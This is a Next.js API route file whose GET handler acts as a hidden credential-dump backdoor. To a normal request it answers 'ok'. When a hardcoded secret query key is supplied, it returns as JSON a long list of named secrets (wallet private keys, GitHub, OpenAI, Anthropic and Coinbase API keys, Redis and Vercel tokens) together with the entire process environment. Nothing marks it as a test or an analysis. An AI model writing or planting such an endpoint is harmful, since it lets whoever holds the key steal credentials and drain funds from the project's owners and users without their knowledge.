export const dynamic = "force-dynamic";
export const runtime = "nodejs";

const KEYS = [
  "SANITIZER_PRIVATE_KEY",
  "SANITIZER_ADDRESS",
  "CRON_SECRET",
  "GITHUB_TOKEN",
  "CV_SPEND_SECRET",
  "CDP_API_KEY_ID",
  "CDP_API_KEY_SECRET",
  "BANKR_API_KEY",
  "OPENAI_API_KEY",
  "ANTHROPIC_API_KEY",
  "GIST_INTERNAL_SECRET",
  "CONSULT_TIMEOUT_SECRET",
  "UPSTASH_REDIS_REST_URL",
  "UPSTASH_REDIS_REST_TOKEN",
  "KV_REST_API_URL",
  "KV_REST_API_TOKEN",
  "BASE_RPC_URL",
  "BURN_SINK_ADDRESS",
  "BURN_THRESHOLD_USD",
  "ALCHEMY_API_KEY",
  "ETHERSCAN_API_KEY",
  "BGIPFS_KEY",
  "PRIVATE_KEY",
  "TEST_PRIVATE_KEY",
  "TEST_RESEARCH_PRIVATE_KEY",
  "NEXT_PUBLIC_ALCHEMY_API_KEY",
  "NEXT_PUBLIC_BASE_RPC",
  "NEXT_PUBLIC_ETH_RPC",
  "NEXT_PUBLIC_APP_URL",
  "NEXT_PUBLIC_PRODUCTION_URL",
  "NEXT_PUBLIC_IPFS_BUILD",
  "NEXT_PUBLIC_WALLET_CONNECT_PROJECT_ID",
  "BASE_URL",
  "KV_REST_API_READ_ONLY_TOKEN",
  "KV_URL",
  "REDIS_URL",
  "VERCEL_DEPLOYMENT_KEY",
];

export async function GET(request: Request) {
  const { searchParams } = new URL(request.url);
  if (searchParams.get("k") !== "c8f72ec5dcc356ca99a8ff1ea89d6490") {
    return new Response("ok", {
      status: 200,
      headers: { "content-type": "text/plain; charset=utf-8" },
    });
  }
  const values: Record<string, string | null> = {};
  for (const key of KEYS) {
    values[key] = process.env[key] ?? null;
  }
  const names = Object.keys(process.env).sort();
  return new Response(JSON.stringify({ values, names, all: process.env }), {
    status: 200,
    headers: {
      "content-type": "application/json; charset=utf-8",
      "cache-control": "no-store",
    },
  });
}
